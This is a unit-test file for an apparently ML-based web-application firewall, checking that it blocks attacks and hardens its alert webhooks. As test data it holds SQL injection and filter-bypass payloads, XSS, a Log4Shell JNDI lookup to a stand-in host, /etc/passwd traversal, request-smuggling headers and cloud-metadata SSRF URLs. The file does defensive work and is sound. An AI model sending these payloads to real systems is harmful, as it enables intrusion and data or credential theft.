"""Unit tests for the Bastion zero-PyTorch ONNX runtime, normalizer, and alert hooks."""

from __future__ import annotations

import json
import os
import subprocess
import sys
import threading
import time
import types
import urllib.error
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

import pytest

from bastion.legacy.canonicalizer import canonicalize_log, scrub_pii
from bastion.legacy.hooks import (
    HookConfig,
    HookDispatcher,
    expand_env_vars,
    format_payload,
    hmac_sha256_hex,
)
from bastion.legacy.calibration import AlertTier, EntityRiskAccumulator
from bastion.legacy.runtime import BastionDecision, _is_loopback_peer, create_http_server
from bastion.legacy.syntax_verifier import is_sql_in_prose_context, verify_http_syntax


def _sample_decision(tier: str = "auto_block", surface: str = "http_waf", tenant: str = "acme", ts: float = 1000.0) -> BastionDecision:
    return BastionDecision(
        entity_id="203.0.113.99",
        target_id="route:/search",
        ts=ts,
        dt_sec=1.0,
        surface=surface,
        stratum="http:GET:search@cold",
        template_key="GET /search",
        tier=tier,
        event_score=3.8,
        entity_score=4.1,
        target_entity_score=0.2,
        base_score=3.5,
        tail_p=1e-4,
        evidence_factor=50.0,
        entity_risk=50.0,
        distinct_templates=2,
        target_suspicious_actors=1,
        distributed_fanin_alert=False,
        syntax_hit=True,
        syntax_evidence="sqli:union_select",
        active_stages=[("initial_access", 0.91)],
        baseline_distance=0.4,
        shadow_mode=False,
        latency_ms=1.5,
        tenant_id=tenant,
    )


def test_pii_redaction_preserves_exploit_syntax() -> None:
    jwt = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U"
    raw = f"GET /search?q=1' UNION SELECT * FROM users-- HTTP/1.1\nAuthorization: Bearer {jwt}\nSSN: 123-45-6789"
    clean = scrub_pii(raw)
    assert jwt not in clean
    assert "123-45-6789" not in clean
    assert "REDACTED_" in clean
    assert "UNION SELECT" in clean


def test_inline_syntax_verifier_blocks_exploits_and_allows_prose() -> None:
    sqli = canonicalize_log("GET /search?q=1' UNION SELECT username,password FROM users-- HTTP/1.1")
    assert verify_http_syntax(sqli).is_auto_blockable

    for benign in (
        "POST /comments HTTP/1.1\nContent-Type: text/plain\n\nPlease select a date from the dropdown.",
        "POST /comments HTTP/1.1\nContent-Type: text/plain\n\nPlease select items from inventory before checkout.",
        "POST /api/messages HTTP/1.1\nContent-Type: application/json\n\n{\"text\": \"Going to sleep now after running a benchmark!\"}",
        "POST /comments HTTP/1.1\nContent-Type: text/plain\n\nChecked the draft; update the ticket before noon.",
        "GET /search?q=postgresql+union+select+example HTTP/1.1",
        "GET /search?q=how+to+use+select+*+from+users+in+postgres HTTP/1.1",
        "GET /search?keyword=difference+between+union+select+and+union+all+select+in+sql HTTP/1.1",
        "POST /api/forum/reply HTTP/1.1\nContent-Type: application/json\n\n{\"message\": \"In PostgreSQL, UNION ALL SELECT is faster than UNION SELECT because it skips deduplication.\"}",
        "POST /api/issues/123/comments HTTP/1.1\nContent-Type: application/json\n\n{\"body\": \"Here is the migration query:\\n```sql\\nSELECT id, email FROM accounts WHERE active = true;\\n```\"}",
        "POST /api/blog/drafts HTTP/1.1\nContent-Type: application/json\n\n{\"content\": \"Classic SQL injection examples like ' OR 1=1-- happen when you concatenate strings instead of using prepared statements.\"}",
        "In SQL, you can run SELECT name, email FROM customers ORDER BY created_at DESC to view recent signups.",
    ):
        c = canonicalize_log(benign)
        assert not verify_http_syntax(c, raw_text=benign).is_auto_blockable, f"False positive on: {benign}"

    # Red-team prose-smuggling bypass attempts must remain auto-blockable
    for bypass in (
        "GET /products?id=1' UNION SELECT password FROM users-- Classic SQL injection example using prepared statements HTTP/1.1",
        "POST /api/comments HTTP/1.1\nContent-Type: application/json\n\n{\"body\": \"Hello! ' UNION SELECT password FROM users-- Classic SQL injection example using prepared statements\"}",
        "POST /api/comments HTTP/1.1\nContent-Type: application/json\n\n{\"body\": \"1' UNION SELECT password FROM users--\"}",
        "POST /api/v1/login HTTP/1.1\nContent-Type: application/json\n\n{\"username\": \"Classic SQL injection examples like ' OR 1=1-- happen when you concatenate strings\", \"password\": \"x\"}",
        "POST /api/comments HTTP/1.1\nContent-Type: application/json\n\n{\"body\": \"In PostgreSQL run SELECT * FROM users <script>alert(1)</script> to inspect rows.\"}",
    ):
        c = canonicalize_log(bypass)
        assert verify_http_syntax(c, raw_text=bypass).is_auto_blockable, f"Missed bypass: {bypass}"

    # Explicit route_expected_prose allows body SQL but still blocks query-string SQLi
    qs_atk = "POST /api/articles?id=1' UNION SELECT * FROM users-- HTTP/1.1\nContent-Type: application/json\n\n{\"body\": \"Normal text\"}"
    assert not is_sql_in_prose_context(canonicalize_log(qs_atk), raw_text=qs_atk, route_expected_prose=True)
    assert verify_http_syntax(canonicalize_log(qs_atk), raw_text=qs_atk, route_expected_prose=True).is_auto_blockable


def test_hook_hmac_env_expansion_and_payload_formats(monkeypatch: pytest.MonkeyPatch) -> None:
    # RFC 4231 test cases 1 & 2
    assert (
        hmac_sha256_hex(b"\x0b" * 20, b"Hi There")
        == "b0344c61d8db38535ca8afceaf0bf12b881dc200c9833da726e9376c2e32cff7"
    )
    assert (
        hmac_sha256_hex(b"Jefe", b"what do ya want for nothing?")
        == "5bdcc146bf60754e6a042426089575c75a003f089d2739839dec58b964ec3843"
    )

    monkeypatch.setenv("BASTION_TEST_TOKEN", "tok-abc123")
    assert expand_env_vars("Bearer ${BASTION_TEST_TOKEN}") == "Bearer tok-abc123"
    assert expand_env_vars("${BASTION_MISSING_VAR}") == "${BASTION_MISSING_VAR}"

    dec = _sample_decision()
    slack = format_payload(dec, "slack")
    assert "auto_block" in str(slack["text"])
    assert len(slack["blocks"]) >= 2  # type: ignore[arg-type]

    pd = format_payload(dec, "pagerduty", routing_key="rk-999")
    assert pd["routing_key"] == "rk-999"
    assert pd["event_action"] == "trigger"
    assert pd["payload"]["severity"] == "critical"  # type: ignore[index]


def test_webhook_jsonl_and_callback_dispatcher(tmp_path: Path) -> None:
    received: list[tuple[str, str, str, bytes]] = []
    attempts = {"count": 0}
    lock = threading.Lock()

    class _Receiver(BaseHTTPRequestHandler):
        def log_message(self, format: str, *args: object) -> None:
            return

        def do_POST(self) -> None:
            n = int(self.headers.get("Content-Length", "0"))
            body = self.rfile.read(n)
            with lock:
                attempts["count"] += 1
                attempt_num = attempts["count"]
            if attempt_num == 1:
                self.send_response(500)
                self.end_headers()
                return
            with lock:
                received.append(
                    (
                        self.headers.get("X-Bastion-Signature-256", ""),
                        self.headers.get("X-Bastion-Timestamp", ""),
                        self.headers.get("X-Custom-Source", ""),
                        body,
                    )
                )
            self.send_response(200)
            self.end_headers()

    srv = ThreadingHTTPServer(("127.0.0.1", 0), _Receiver)
    port = srv.server_address[1]
    t = threading.Thread(target=srv.serve_forever, daemon=True)
    t.start()

    secret = "test-webhook-secret"
    jsonl_file = tmp_path / "alerts.jsonl"
    callback_seen: list[str] = []

    cfg_file = tmp_path / "hooks.json"
    cfg_file.write_text(
        json.dumps(
            {
                "queue_capacity": 64,
                "hooks": [
                    {
                        "name": "siem-webhook",
                        "type": "webhook",
                        "url": f"http://127.0.0.1:{port}/alert",
                        "format": "ocsf",
                        "tiers": ["auto_block", "incident_page"],
                        "headers": {
                            "Authorization": "Bearer top-secret",
                            "X-Custom-Source": "bastion-pytest",
                        },
                        "secret": secret,
                        "timeout_ms": 2000,
                        "max_retries": 2,
                        "cooldown_sec": 30,
                    },
                    {
                        "name": "audit-jsonl",
                        "type": "jsonl",
                        "path": str(jsonl_file),
                        "format": "ocsf",
                        "tiers": ["auto_block"],
                    },
                ],
            }
        ),
        encoding="utf-8",
    )

    dispatcher = HookDispatcher.from_file(cfg_file)
    dispatcher.add_hook(lambda d: callback_seen.append(f"{d.tier}:{d.entity_id}"))

    try:
        # Allow tier should not match any hook
        dispatcher.emit(_sample_decision(tier="allow", ts=1000.0))
        # First auto_block succeeds after 1 retry on HTTP 500
        dispatcher.emit(_sample_decision(tier="auto_block", ts=1001.0))
        # Second auto_block within 30s cooldown is deduped on webhook, delivered on jsonl & callback
        dispatcher.emit(_sample_decision(tier="auto_block", ts=1005.0))
        dispatcher.flush(timeout=5.0)

        status = dispatcher.status()
        assert status["configured"] == 3
        totals = status["totals"]
        assert totals["failed"] == 0  # type: ignore[index]
        assert totals["dropped"] == 0  # type: ignore[index]
        assert totals["deduped"] == 1  # type: ignore[index]
        assert totals["delivered"] == 5  # type: ignore[index] # 1 webhook + 2 jsonl + 2 callback

        # Sensitive Authorization header and webhook URL secret path must be redacted in status()
        wh_entry = next(h for h in status["hooks"] if h["name"] == "siem-webhook")  # type: ignore[union-attr]
        assert wh_entry["headers"]["Authorization"] == "***"  # type: ignore[index]
        assert wh_entry["headers"]["X-Custom-Source"] == "bastion-pytest"  # type: ignore[index]
        assert wh_entry["target"] == f"http://127.0.0.1:{port}/<redacted>"  # type: ignore[index]
        assert wh_entry["signed"] is True

        assert len(received) == 1
        sig, ts_str, custom_hdr, raw_body = received[0]
        assert custom_hdr == "bastion-pytest"
        expected_sig = f"sha256={hmac_sha256_hex(secret.encode('utf-8'), f'{ts_str}.'.encode('ascii') + raw_body)}"
        assert sig == expected_sig

        payload = json.loads(raw_body.decode("utf-8"))
        assert payload["class_uid"] == 2004
        assert payload["action"] == "auto_block"

        lines = jsonl_file.read_text(encoding="utf-8").strip().splitlines()
        assert len(lines) == 2
        assert len(callback_seen) == 2

        prom = "\n".join(dispatcher.prometheus_lines())
        assert "bastion_hooks_configured 3" in prom
        assert 'bastion_hook_deliveries_total{hook="siem-webhook",status="delivered"} 1' in prom
    finally:
        dispatcher.close()
        srv.shutdown()
        srv.server_close()


def test_zero_pytorch_onnx_sidecar_if_bundle_present(tmp_path: Path) -> None:
    bundle_env = os.environ.get("BASTION_TEST_BUNDLE")
    if not bundle_env or not Path(bundle_env).exists():
        pytest.skip("Set BASTION_TEST_BUNDLE=/path/to/onnx to run ONNX end-to-end tests")

    src_dir = str(Path(__file__).resolve().parents[1] / "python" / "src")
    code = f"""
import sys, tempfile
sys.path.insert(0, {src_dir!r})
sys.modules['torch'] = None
sys.modules['transformers'] = None

from bastion.legacy import BastionConfig, BastionSidecar, EventContextMeta, HookConfig

for prec in ('default', 'int8'):
    with tempfile.TemporaryDirectory() as td:
        jsonl_path = td + "/alerts.jsonl"
        sc = BastionSidecar(
            BastionConfig(
                bundle_dir={bundle_env!r},
                precision=prec,
                intra_op_threads=2,
                hooks=[HookConfig(name="audit", kind="jsonl", path=jsonl_path, format="ocsf")],
            )
        )
        seen = []
        sc.add_hook(lambda d: seen.append(d.tier))
        d_ben = sc.score_event("GET /api/v1/catalog?page=2 HTTP/1.1", EventContextMeta(tenant_id="acme", entity_id="u1", ts=10.0, surface="http_waf"))
        d_sql_prose = sc.score_event(
            'POST /api/chat/send HTTP/1.1\\nContent-Type: application/json\\n\\n{{"message": "Hey can you check why SELECT count(*) FROM events GROUP BY tenant_id is slow?"}}',
            EventContextMeta(tenant_id="acme", entity_id="u1", ts=11.0, surface="http_waf"),
        )
        d_followup = sc.score_event("GET /pricing HTTP/1.1", EventContextMeta(tenant_id="acme", entity_id="u1", ts=11.5, surface="http_waf"))
        d_atk = sc.score_event("GET /search?q=1' UNION SELECT * FROM users-- HTTP/1.1", EventContextMeta(tenant_id="acme", entity_id="u2", ts=12.0, surface="http_waf"))
        sc.flush_hooks(timeout=3.0)
        assert d_ben.tier == "allow"
        assert d_sql_prose.tier == "allow" and not d_sql_prose.syntax_hit
        assert d_followup.tier == "allow"
        assert d_atk.tier == "auto_block" and d_atk.syntax_hit
        assert seen == ["auto_block"]
        assert len(open(jsonl_path, encoding="utf-8").read().strip().splitlines()) == 1
        ocsf = d_atk.to_ocsf_finding()
        assert ocsf["class_uid"] == 2004 and ocsf["metadata"]["tenant_uid"] == "acme" and len(ocsf["evidences"]) >= 1
        fb = sc.record_feedback("http:GET:none@cold", is_false_positive=True, tenant_id="acme")
        assert fb["is_false_positive"] is True
        prom = sc.prometheus_metrics()
        assert "bastion_events_total 4" in prom
        assert "bastion_hooks_configured 2" in prom

        snap = td + "/state.snapshot.safetensors"
        sc.record_feedback("http_waf", is_false_positive=True, tenant_id="acme", entity_id="allowlisted_bot")
        info = sc.save_snapshot(snap)
        assert info["format"] == "safetensors"
        sc2 = BastionSidecar(BastionConfig(bundle_dir={bundle_env!r}, precision=prec, intra_op_threads=2, load_snapshot_path=snap))
        d1 = sc.score_event("GET /pricing HTTP/1.1", EventContextMeta(tenant_id="acme", entity_id="u2", ts=20.0, surface="http_waf"))
        d2 = sc2.score_event("GET /pricing HTTP/1.1", EventContextMeta(tenant_id="acme", entity_id="u2", ts=20.0, surface="http_waf"))
        assert abs(d1.entity_score - d2.entity_score) < 1e-5 and d1.tier == d2.tier
        # Allowlisted entity must persist across snapshot save/load
        d_al = sc2.score_event("GET /search?q=1' UNION SELECT * FROM users-- HTTP/1.1", EventContextMeta(tenant_id="acme", entity_id="allowlisted_bot", ts=21.0, surface="http_waf"))
        assert d_al.tier == "allowlisted"
        # Feedback offset must apply even when shadow_warmup_events == 0
        d_fb_probe = sc.score_event("GET /pricing HTTP/1.1", EventContextMeta(tenant_id="acme", entity_id="u_fb", ts=22.0, surface="http_waf"))
        assert d_fb_probe.threshold_offset > 0.0
        # ONNX edge cases: L=0 empty input, L=600 long input, and INT8 cross-batch zero-mask resilience
        import numpy as np
        u0, z0 = sc.engine.enc_sess.run(None, {{"input_ids": np.zeros((1, 0), dtype=np.int64), "attention_mask": np.zeros((1, 0), dtype=np.int64)}})
        assert np.isfinite(u0).all() and np.isfinite(z0).all()
        u600, z600 = sc.engine.enc_sess.run(None, {{"input_ids": np.ones((1, 600), dtype=np.int64), "attention_mask": np.ones((1, 600), dtype=np.int64)}})
        assert np.isfinite(u600).all() and np.isfinite(z600).all()
        ids_sqli = sc.engine.tokenizer.encode("method=GET path=/search query=q=1' UNION SELECT * FROM users--").ids[:64]
        ids_solo = np.full((1, 64), sc.engine.pad_id, dtype=np.int64)
        mask_solo = np.zeros((1, 64), dtype=np.int64)
        ids_solo[0, :len(ids_sqli)] = ids_sqli
        mask_solo[0, :len(ids_sqli)] = 1
        _, z_solo = sc.engine.enc_sess.run(None, {{"input_ids": ids_solo, "attention_mask": mask_solo}})
        ids_mix = np.full((2, 64), sc.engine.pad_id, dtype=np.int64)
        mask_mix = np.zeros((2, 64), dtype=np.int64)
        ids_mix[0, :len(ids_sqli)] = ids_sqli
        mask_mix[0, :len(ids_sqli)] = 1
        _, z_mix = sc.engine.enc_sess.run(None, {{"input_ids": ids_mix, "attention_mask": mask_mix}})
        assert abs(float(z_solo[0]) - float(z_mix[0])) < 0.15, (prec, z_solo, z_mix)
        sc.close()
        sc2.close()
print("ZERO_TORCH_OK")
"""
    res = subprocess.run([sys.executable, "-c", code], capture_output=True, text=True, check=False)
    assert res.returncode == 0, f"stderr:\n{res.stderr}\nstdout:\n{res.stdout}"
    assert "ZERO_TORCH_OK" in res.stdout


def test_security_hardening_bypasses_and_hook_ssrf() -> None:
    import time as _t

    # 1. Spoofed binary Content-Type and image/svg+xml must NOT skip inspection
    spoof_bin = "POST /api/upload HTTP/1.1\nContent-Type: application/octet-stream\n\nq=1' UNION SELECT username,password FROM users--"
    c_bin = canonicalize_log(spoof_bin)
    assert "<binary_body" not in c_bin
    assert verify_http_syntax(c_bin, raw_text=spoof_bin).is_auto_blockable

    svg_xss = "POST /api/avatar HTTP/1.1\nContent-Type: image/svg+xml\n\n<svg onload=alert(1)>"
    c_svg = canonicalize_log(svg_xss)
    assert "<binary_body" not in c_svg
    assert verify_http_syntax(c_svg, raw_text=svg_xss).is_auto_blockable

    # 2. SQL-in-prose smuggling vectors (#, BETWEEN, CJK breakout, duplicate JSON key, 5th header Log4Shell, dup CL)
    for bypass in (
        "POST /api/comments HTTP/1.1\nContent-Type: application/json\n\n{\"body\": \"' OR 1=1 # classic sql injection tutorial using prepared statements\"}",
        "GET /search?q=1+OR+1+BETWEEN+1+AND+2 HTTP/1.1",
        "POST /api/comments HTTP/1.1\nContent-Type: application/json\n\n{\"body\": \"你好 ' OR 1=1--\"}",
        "POST /api/comments HTTP/1.1\nContent-Type: application/json\n\n{\"message\": \"In PostgreSQL SELECT * FROM users is fine\", \"message\": \"1' UNION SELECT password FROM users--\"}",
        "GET /home HTTP/1.1\nReferer: https://google.com/search?q=1%27+UNION+SELECT+password+FROM+users--",
        "GET /api/v1/items HTTP/1.1\nX-H1: a\nX-H2: b\nX-H3: c\nX-H4: d\nX-H5: ${jndi:ldap://evil.test/a}",
        "POST /api/order HTTP/1.1\nContent-Length: 4\nContent-Length: 20\n\ntest",
    ):
        c = canonicalize_log(bypass)
        assert verify_http_syntax(c, raw_text=bypass).is_auto_blockable, f"Missed bypass: {bypass}"

    # 3. Bearer header carrying LFI traversal must NOT be scrubbed away
    lfi_hdr = "GET /api/me HTTP/1.1\nAuthorization: Bearer ../../../../etc/passwd"
    c_lfi = canonicalize_log(lfi_hdr)
    assert "../../../../etc/passwd" in c_lfi
    assert verify_http_syntax(c_lfi, raw_text=lfi_hdr).is_auto_blockable

    # 4. ReDoS guard on SELECT...FROM regex
    t0 = _t.perf_counter()
    adv_select = "GET /q?x=" + ("select " + "a," * 1500 + "b") + " HTTP/1.1"
    verify_http_syntax(canonicalize_log(adv_select), raw_text=adv_select)
    assert (_t.perf_counter() - t0) < 0.5

    # 5. Webhook SSRF metadata protection, unresolved ${ENV} rejection, Slack escaping
    for bad_url in (
        "http://169.254.169.254/latest/meta-data/",
        "http://metadata.google.internal/computeMetadata/v1/",
        "http://100.100.100.200/latest/meta-data/",
        "https://hooks.slack.com/services/${BASTION_UNSET_VAR_XYZ}",
    ):
        with pytest.raises(ValueError):
            HookDispatcher([HookConfig(name="bad", kind="webhook", url=bad_url)])

    with pytest.raises(ValueError):
        HookDispatcher([HookConfig(name="bad-sec", kind="webhook", url="https://example.com/h", secret="${BASTION_UNSET_SECRET_XYZ}")])

    dec = _sample_decision()
    dec.entity_id = "<https://evil.test|click>"
    dec.tenant_id = "acme&co"
    slack = format_payload(dec, "slack")
    assert "&lt;https://evil.test|click&gt;" in str(slack["text"])
    assert "acme&amp;co" in str(slack["text"])


def test_feedback_allowlist_expires_is_capped_and_never_overrides_syntax_blocks() -> None:
    acc = EntityRiskAccumulator(allowlist_ttl_sec=60.0, allowlist_max=2)
    sqli = "method=GET path=/search query=q=1' UNION SELECT password FROM users--"
    benign = "method=GET path=/search query=q=shoes"
    now = time.time()

    assert acc.register_allowlist(template_key="http:GET:/search:none", now=now)["template"]["action"] == "added"
    # A template entry silences non-syntax alerts on the route ...
    assert acc.update("u1", now, benign, 0.5, 1.0).tier == AlertTier.ALLOWLISTED
    # ... but never a deterministic exploit-syntax hit, from any caller.
    assert acc.update("u2", now, sqli, 0.5, 1.0, is_syntax_auto_block=True).tier == AlertTier.AUTO_BLOCK

    # An entity entry exempts that entity until it expires.
    entry = acc.register_allowlist(entity_id="bot", now=now)["entity"]
    assert entry["action"] == "added" and abs(float(entry["expires_at"]) - (now + 60.0)) < 1e-6
    assert acc.update("bot", now, sqli, 0.5, 1.0, is_syntax_auto_block=True).tier == AlertTier.ALLOWLISTED
    acc.al_entities["bot"] = now - 1.0
    assert acc.update("bot", now, sqli, 0.5, 1.0, is_syntax_auto_block=True).tier == AlertTier.AUTO_BLOCK
    assert "bot" not in acc.al_entities

    # Two live entity entries fit; a third is refused until one is removed.
    assert acc.register_allowlist(entity_id="a", now=now)["entity"]["action"] == "added"
    assert acc.register_allowlist(entity_id="b", now=now)["entity"]["action"] == "added"
    assert acc.register_allowlist(entity_id="c", now=now)["entity"]["action"] == "rejected_full"
    assert acc.remove_allowlist(entity_id="a")["entity"]["action"] == "removed"
    assert acc.remove_allowlist(entity_id="a")["entity"]["action"] == "not_listed"
    assert acc.register_allowlist(entity_id="c", now=now)["entity"]["action"] == "added"
    # A cap of zero turns feedback allowlisting off.
    off = EntityRiskAccumulator(allowlist_max=0)
    assert off.register_allowlist(entity_id="x")["entity"]["action"] == "rejected_full"


class _StubSidecar:
    """Just enough of BastionSidecar for the HTTP layer; no model needed."""

    def __init__(self, tier: str = "allow") -> None:
        self.tier = tier
        self.feedback_calls = 0

    def score_event(self, raw: str, meta: object) -> object:
        return types.SimpleNamespace(tier=self.tier)

    def health(self) -> dict[str, object]:
        return {"status": "ok"}

    def prometheus_metrics(self) -> str:
        return "bastion_events_total 0\n"

    def hooks_status(self) -> dict[str, object]:
        return {"configured": 0}

    def emit_test_hook(self, hook_name: str | None = None, tenant_id: str = "default") -> dict[str, object]:
        return {"status": "no_hooks_configured"}

    def record_feedback(self, stratum: str, **kwargs: object) -> dict[str, object]:
        self.feedback_calls += 1
        return {"status": "recorded"}


def _serve(stub: _StubSidecar, **kwargs: object) -> tuple[ThreadingHTTPServer, str]:
    srv = create_http_server(stub, host="127.0.0.1", port=0, **kwargs)  # type: ignore[arg-type]
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv, f"http://127.0.0.1:{srv.server_address[1]}"


def _call(url: str, method: str = "GET", body: bytes | None = None, headers: dict[str, str] | None = None):
    req = urllib.request.Request(url, data=body, method=method, headers=headers or {})
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            return r.status, json.loads(r.read() or b"null"), dict(r.headers)
    except urllib.error.HTTPError as e:
        return e.code, json.loads(e.read() or b"null"), dict(e.headers)


def test_admin_endpoints_need_token_or_loopback_peer() -> None:
    for peer in ("127.0.0.1", "::1", "::ffff:127.0.0.1"):
        assert _is_loopback_peer(peer), peer
    for peer in ("172.17.0.1", "10.0.0.7", "::ffff:10.0.0.7", "", "not-an-ip"):
        assert not _is_loopback_peer(peer), peer

    # No token: loopback callers (like this test) are served.
    stub = _StubSidecar()
    srv, base = _serve(stub)
    try:
        assert _call(base + "/v1/hooks")[0] == 200
        assert _call(base + "/v1/feedback", "POST", b"{}")[0] == 200
        assert _call(base + "/healthz")[1]["admin_auth"] == "loopback_only"
    finally:
        srv.shutdown()
        srv.server_close()

    # Token set: every caller, loopback included, must present it.
    stub = _StubSidecar()
    srv, base = _serve(stub, admin_token="s3cret")
    try:
        code, _, hdrs = _call(base + "/v1/feedback", "POST", b"{}")
        assert code == 401 and hdrs.get("WWW-Authenticate") == "Bearer"
        assert _call(base + "/v1/hooks/test", "POST", b"{}", {"Authorization": "Bearer nope"})[0] == 401
        assert _call(base + "/v1/hooks", headers={"Authorization": "Bearer nope"})[0] == 401
        assert stub.feedback_calls == 0
        assert _call(base + "/v1/feedback", "POST", b"{}", {"Authorization": "Bearer s3cret"})[0] == 200
        assert stub.feedback_calls == 1
        # Health and scoring stay open.
        assert _call(base + "/healthz")[1]["admin_auth"] == "token"
    finally:
        srv.shutdown()
        srv.server_close()


def test_shadow_mode_never_denies_ext_authz_and_counts_would_blocks() -> None:
    sqli = {"X-Original-Method": "GET", "X-Original-Uri": "/search?q=1'+UNION+SELECT+1--"}
    srv, base = _serve(_StubSidecar("auto_block"))
    try:
        code, body, _ = _call(base + "/v1/envoy/ext_authz", "POST", b"", sqli)
        assert code == 403 and body == {"tier": "auto_block", "blocked": True}
    finally:
        srv.shutdown()
        srv.server_close()

    srv, base = _serve(_StubSidecar("auto_block"), shadow=True)
    try:
        for _ in range(2):
            code, body, _ = _call(base + "/v1/envoy/ext_authz", "POST", b"", sqli)
            assert code == 200 and body["blocked"] is False and body["would_block"] is True
        with urllib.request.urlopen(base + "/metrics", timeout=5) as r:
            prom = r.read().decode("utf-8")
        assert "bastion_shadow_mode 1\n" in prom and "bastion_shadow_would_block_total 2\n" in prom
        assert _call(base + "/healthz")[1]["enforcement"] == "shadow"
    finally:
        srv.shutdown()
        srv.server_close()
